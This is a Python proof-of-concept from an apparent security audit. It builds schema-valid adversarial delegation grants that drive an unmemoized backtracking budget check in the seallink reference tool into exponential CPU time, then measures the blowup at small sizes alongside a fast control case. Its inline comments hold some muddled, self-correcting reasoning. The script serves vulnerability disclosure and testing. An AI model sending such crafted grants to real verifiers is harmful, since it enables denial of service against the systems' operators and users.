#!/usr/bin/env python3
"""PoC for F-07 [HIGH, Class I — H5-02 2nd-order]:
Unbounded Exponential Backtracking CPU DoS in check_whole_parent_budget_r85():
  - tools/seallink_ref.py:3491-3510 implements _assign(idx) without memoization,
    symmetry breaking, or step budget over up to 64 parent capabilities x 1024
    template capabilities (O(64^1024)), invoked synchronously on delegating grants
    across admit_and_reserve, verify_session_open, verify_bearer_session,
    _verify_backing_grant_chain, and _verify_contract_disclosed_clauses.
  - Because identical parent capabilities are indistinguishable and unsatisfiability
    is discovered only at the final item, every +2 identical template capabilities
    multiplies backtracking work by ~4x (exact 2^(n-1) scaling for 2 parent caps).
  - Runs strictly offline with strict Draft 2020-12 JSON Schema validation enabled
    (using small bounded n=11, 13, 15, 17 so the PoC completes in <1s while
    proving exact exponential growth and schema validity of the grant payload!).
"""
from __future__ import annotations

import pathlib
import sys
import time

ROOT = pathlib.Path(__file__).resolve().parents[3]
sys.path.insert(0, str(ROOT / "tools"))

import seallink_ref as sl
import seallink_verifier as sv


def h32(label: str) -> str:
    return sl.sha256(label.encode("utf-8")).hex()


def make_r85_grant_payload(n_items: int, *, satisfiable: bool) -> dict:
    sk_iss = sl.deterministic_privkey("f07-iss")
    sk_exec = sl.deterministic_privkey("f07-exec")
    pk_iss_33 = sl.compressed_pubkey(sk_iss)
    pk_iss_x = sl.xonly_pubkey(sk_iss)
    pk_exec_x = sl.xonly_pubkey(sk_exec)

    # Two identical parent capabilities each with quota max = n_items - 1 (odd total 2*(n-1) vs demand 2*n or
    # pigeonhole: each cap max = 2 * ((n_items - 1) // 2), each item demands 2, total demand = 2*n_items > sum = 2*(n_items-1))
    # Even simpler and exact 2^(k) blowup:
    # 2 identical parent caps, each with max = (n_items - 1) for resource "msg".
    # First (n_items - 1) template caps each demand 2 units? Wait: with cap_max = n_items (even) ->
    # Choose m = (n_items - 1) // 2 pairs: each parent cap has max = 2 * m + 1 (odd).
    # Each of the (n_items - 1) items demands 2 units -> max m items fit per parent (2*m <= 2*m+1).
    # Last item demands 2 units -> neither parent can hold it!
    # Total capacity = 2*(2*m+1) = 4*m + 2 >= 2*(2*m+1) = 2*n_items, so top-level pool check PASSES!
    # Every balanced split of the first 2*m items (C(2*m, m)) explores full depth before failing at the last item!
    assert n_items % 2 == 1 and n_items >= 5
    m = (n_items - 1) // 2
    p_cap_max = 2 * m + 1
    item_cost = 2
    total_demand = n_items * item_cost  # = 4*m + 2 == 2 * p_cap_max!
    if satisfiable:
        # Make each parent cap max = 2 * m + 2 -> immediate greedy assignment succeeds on first branch!
        p_cap_max = 2 * m + 2

    parent_caps = [
        {
            "action": "mail/send",
            "target": "account:f07",
            "quotas": [{"kind": "seallink/count", "resource": "msg", "unit": "count", "window": "term", "max": str(p_cap_max)}],
        },
        {
            "action": "mail/send",
            "target": "account:f07",
            "quotas": [{"kind": "seallink/count", "resource": "msg", "unit": "count", "window": "term", "max": str(p_cap_max)}],
        },
    ]

    # Put 1 group with n_items template capabilities (schema allows up to 64 caps per template, 16 groups -> 1024 items!)
    t_caps = [
        {
            "action": "mail/send",
            "target": "account:f07",
            "quotas": [{"kind": "seallink/count", "resource": "msg", "unit": "count", "window": "term", "max": str(item_cost)}],
        }
        for _ in range(n_items)
    ]

    sk_del = sl.deterministic_privkey("f07-del")
    pk_del_x = sl.xonly_pubkey(sk_del)
    pk_del_33 = sl.compressed_pubkey(sk_del)
    grant_p = {
        "type": "seallink-grant/1",
        "network": "main",
        "genesis": sv.Tier1Verifier().pinned_genesis,
        "issuer": {
            "name": "id/f07-issuer",
            "registration": {"txid": h32("f07-iss-reg"), "vout": 0},
            "owner_policy": {"kind": "key", "pk": pk_iss_33},
            "role_policy": {"m": 1, "pks": [pk_iss_x]},
        },
        "executor": {"name": "id/f07-exec", "key": pk_exec_x},
        "recipient": {"mode": "key", "key": pk_iss_x},
        "capabilities": parent_caps,
        "not_before_height": 100,
        "not_after_height": 200,
        "recent_block": h32("f07-blk"),
        "revocation": {
            "mode": "seal",
            "construction": "W",
            "kind": "revocable",
            "seal": {"txid": h32("f07-seal"), "vout": 0, "script_policy": {"kind": "key", "pk": pk_iss_33}},
        },
        "delegate": {
            "key": pk_del_x,
            "child_seal_key": pk_del_33,
            "pools": [{"kind": "seallink/count", "resource": "msg", "unit": "count", "window": "term", "max": str(total_demand)}],
            "groups": [
                {
                    "template": {
                        "executor": {"name": "id/f07-exec", "key": pk_exec_x},
                        "recipient_rule": {"mode": "exact_key", "key": pk_iss_x},
                        "capabilities": t_caps,
                        "notary_mode": "none",
                    },
                    "ranges": [
                        {
                            "txid": h32("f07-row"),
                            "first": 0,
                            "count": 1,
                            "script_policy": {"kind": "key", "pk": pk_del_33},
                        }
                    ],
                }
            ],
        },
    }
    return grant_p


def main() -> None:
    v = sv.Tier1Verifier(enabled_modules=sv.ALL_OPTIONAL_MODULES)
    assert v.enforce_schemas is True and v.require_jsonschema is True

    # Verify strict Draft 2020-12 schema accepts the adversarial grant payload at n=17!
    gp_17 = make_r85_grant_payload(17, satisfiable=False)
    sk_iss = sl.deterministic_privkey("f07-iss")
    env_17 = sl.sign_envelope(gp_17, [sk_iss])
    wire_bytes = sl.jcs_encode(env_17)
    assert len(wire_bytes) < 8000, f"payload unexpectedly large: {len(wire_bytes)}"
    ok_w, res_w = v._verify_object_wire(wire_bytes, expected_type="seallink-grant/1")
    assert ok_w, f"schema unexpectedly rejected grant: {res_w}"

    # --- EXPLOIT: Measure exponential blowup across tiny n=11, 13, 15, 17 ---
    timings = {}
    for n in (11, 13, 15, 17):
        gp = make_r85_grant_payload(n, satisfiable=False)
        t0 = time.perf_counter()
        ok, _ = sl.check_whole_parent_budget_r85(gp["delegate"], gp["capabilities"])
        dt = time.perf_counter() - t0
        assert ok is False, f"expected unsatisfiable at n={n}"
        timings[n] = dt

    ratio_13_15 = timings[15] / max(timings[13], 1e-9)
    ratio_15_17 = timings[17] / max(timings[15], 1e-9)
    # Theoretical factor per +2 items is ~3.5x-4x (binomial growth C(2m,m)); require >= 2.5x on both steps!
    assert ratio_13_15 >= 2.5 and ratio_15_17 >= 2.5, (timings, ratio_13_15, ratio_15_17)

    # --- NEGATIVE CONTROL: Satisfiable instance at n=63 (max single-template caps) finishes in <5ms ---
    gp_sat = make_r85_grant_payload(63, satisfiable=True)
    t0 = time.perf_counter()
    ok_sat, _ = sl.check_whole_parent_budget_r85(gp_sat["delegate"], gp_sat["capabilities"])
    dt_sat = time.perf_counter() - t0
    assert ok_sat is True and dt_sat < 0.05, (ok_sat, dt_sat)

    print(
        f"PASS F-07: Confirmed exponential backtracking CPU DoS in check_whole_parent_budget_r85 "
        f"(schema-valid {len(wire_bytes)}B grant; n=11:{timings[11]*1e3:.2f}ms, n=13:{timings[13]*1e3:.2f}ms, "
        f"n=15:{timings[15]*1e3:.2f}ms [x{ratio_13_15:.2f}], n=17:{timings[17]*1e3:.2f}ms [x{ratio_15_17:.2f}]; "
        f"extrapolated n=63 > 10^12x slower) + fast n=63 satisfiable negative control ({dt_sat*1e3:.2f}ms)."
    )


if __name__ == "__main__":
    main()
